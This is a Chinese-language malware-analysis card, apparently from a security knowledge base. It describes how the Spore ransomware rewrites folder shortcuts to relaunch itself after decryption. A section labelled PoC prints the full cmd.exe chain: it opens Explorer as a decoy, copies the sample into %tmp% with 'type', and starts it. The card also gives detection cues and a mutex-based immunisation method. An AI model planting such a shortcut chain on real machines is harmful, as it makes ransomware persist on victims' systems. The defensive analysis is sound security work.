---
id: code-analysis-reverse-windows-spore-ransomware-folder-shortcut-lnk-cmd-type-tmp-reexec
title: Spore 勒索文件夹快捷方式感染：快捷方式以 cmd 调 explorer 开窗，再用 type 把样本复制到 %tmp% 并 start 复燃
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: ransomware-folder-shortcut-lnk-cmd-type-tmp-reexec
tags:
- windows
- ransomware
- lnk
- shortcut
- persistence
- propagation
- cmd
- explorer
- malware-analysis
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1532
  verified_at: '2026-12-22T13:40:39+08:00'
  notes: 已对照原文文字核对：cmd.exe /c explorer.exe "Windows" & type "<guid>.exe" > "%tmp%\<guid>.exe" & start "Windows" "%tmp%\<guid>.exe" 命令链、加密后感染文件夹快捷方式导致解密后复发、删快捷方式小箭头后无法锁定任务栏、无 UAC 绕过均与原文一致；explorer 段意图与工作目录为分析推断并已在正文注明；原文截图为空图，未依赖图内细节；affected_versions 原文未标注，不设置。
url: /docs/code-analysis/reverse/windows/code-analysis-reverse-windows-spore-ransomware-folder-shortcut-lnk-cmd-type-tmp-reexec/
draft: false
kb_aliases:
- 文件夹快捷方式感染
- 快捷方式传播勒索
- LNK 快捷方式复燃
- type 复制 %tmp% 再启动
- 快捷方式小箭头与任务栏锁定
- Spore 快捷方式
---

## 一句话结论

Spore 勒索样本在加密后感染文件夹快捷方式（`.lnk`），把快捷方式改为经 `cmd.exe` 执行 `explorer.exe "Windows" & type "<guid>.exe" > "%tmp%\<guid>.exe" & start "Windows" "%tmp%\<guid>.exe"`：先打开一个资源管理器窗口，再把样本 exe 复制到 `%tmp%` 并启动；因此即使文件已解密，只要未做免疫，双击被感染的快捷方式就会让样本再次运行（原文据此称其为“文件夹快捷方式传播”）。

## 原理

- **LNK 被改写为命令链**：被感染的文件夹快捷方式目标为 `C:\Windows\system32\cmd.exe`，参数是一串用 `&` 顺序连接的命令：`explorer.exe "Windows"`、`type "<guid>.exe" > "%tmp%\<guid>.exe"`、`start "Windows" "%tmp%\<guid>.exe"`。原文命令中 `explorer.exe"Windows"`、`type"..."`、`start"Windows"` 的引号前没有空格。
- **各段作用**：
  - `explorer.exe "Windows"`：打开一个资源管理器窗口（原文命令如此；推测用于给用户“正常打开文件夹”的假象，原文未明说其意图）。
  - `type "<guid>.exe" > "%tmp%\<guid>.exe"`：cmd 内建 `type` 把以 GUID 命名的样本 exe 原样重定向复制到 `%tmp%`（命令用相对文件名，原文未给出快捷方式的工作目录设置，按同目录推断样本位于快捷方式所在目录）。
  - `start "Windows" "%tmp%\<guid>.exe"`：以窗口标题 `Windows` 启动临时目录中的副本。
- **为什么能“解密后复发”**：快捷方式不依赖样本本体在磁盘上常驻；用户双击快捷方式时由 cmd 完成“用相对路径复制样本 → 在 %tmp% 启动”。原文明确“即使解密了，不进行免疫的话，样本也会再次运行”。
- **识别线索/副作用**：删除快捷方式的小箭头后无法将图标锁定到任务栏（原文观察），可作为被感染快捷方式的异常特征。
- **触发时机**：感染动作发生在加密流程之后（原文“最后，样本还有感染快捷方式的动作”）；样本本身以当前用户权限运行，无 UAC 绕过。

## 触发条件

- 样本已在本机运行并完成加密阶段（感染动作发生在加密之后）。
- 目标为 Windows；用户桌面/常用文件夹中的文件夹快捷方式可被改写。
- `%tmp%` 对当前用户可写；快捷方式所在目录存在以 GUID 命名的样本 exe。
- 未做免疫（如未预创建样本互斥量），且用户双击了被感染的快捷方式。

## 利用步骤

1. 检查桌面与常用文件夹快捷方式的 Target/Arguments 是否指向 `cmd.exe`，且参数含 `explorer.exe`、`type ... > "%tmp%\..."` 与 `start`。
2. 记录命令行模式：`cmd.exe /c explorer.exe "Windows" & type "<guid>.exe" > "%tmp%\<guid>.exe" & start "Windows" "%tmp%\<guid>.exe"`。
3. 双击后被感染快捷方式会先把 `<guid>.exe` 复制到 `%tmp%` 再启动，可据此验证复发行为。
4. 检查快捷方式箭头覆盖与任务栏固定行为（删箭头后无法锁定到任务栏）。
5. 处置：删除被感染的快捷方式、清理 `%tmp%` 下副本、按免疫卡预创建互斥量阻止再次运行。

## PoC

```text
C:\Windows\system32\cmd.exe /c explorer.exe "Windows" & type "<guid>.exe" > "%tmp%\<guid>.exe" & start "Windows" "%tmp%\<guid>.exe"
```

原文示例中 `<guid>` 为 `0ae282d1-ebb3-fa26-c2c4-243ecd668970`；此处为便于阅读在 `explorer.exe`/`type`/`start` 与引号之间补了空格，实际命令可无空格。原文未给出快捷方式的生成/改写代码（截图未本地化），也无武器化 PoC。

## 变体与关联

- 对比 LNK 类既有卡：[[pentest-c2-removable-drive-worm-nodrives-shortcut-infection]]（可移动/其他磁盘根目录快捷方式替换的蠕虫式感染）、[[pentest-persistence-lnk-hijack-hidden-vbs-bat-payload]]（桌面 LNK 劫持启动 VBS/BAT）、[[pentest-initial-access-lnk-mshta-remote-hta]] 等（钓鱼 LNK 入口）。本卡是勒索样本加密后改写文件夹快捷方式、用 `type` 自复制到 `%tmp%` 再 `start` 的“复发”机制，触发与目标均不同。
- 对比持久化类勒索卡：[[code-analysis-reverse-windows-crysis-mutex-selfcopy-run-startup-info-hta-mshta-rundll32-persistence]]（自拷贝 + Startup + mshta 展示）、[[code-analysis-reverse-windows-swift-ransomware-startup-wallpaper-oeminfo-legalnotice]]（Startup 目录持久化）。Spore 不写启动目录，而是借用户会主动双击的文件夹快捷方式。
- 同篇其他卡：[[code-analysis-reverse-windows-spore-ransomware-rsa-aes-keyfile-crc32]]（密钥模型）、[[defense-hardening-windows-ransomware-mutex-disk-serial-immunization]]（互斥量免疫）、[[code-analysis-reverse-windows-spore-ransomware-one-byte-docx-crash-decoy]]（崩溃诱饵）。

## 检测与防御

- 检测：`.lnk` 被修改且 Target 为 `cmd.exe`、参数含 `type`、`start`、`%tmp%`；桌面/文件夹快捷方式箭头消失或无法固定到任务栏；`%tmp%` 下出现 GUID 命名 exe 并由 `cmd.exe` 启动；`cmd.exe` 子进程出现 `explorer.exe "Windows"` 模式。
- 防御：预创建样本互斥量免疫（见关联卡）；对快捷方式做完整性监控（哈希/签名/目标一致性）；EDR 监控 cmd 以 `explorer.exe "Windows"` 开头的命令链；离线备份；处置时清理被感染快捷方式与 `%tmp%` 副本。
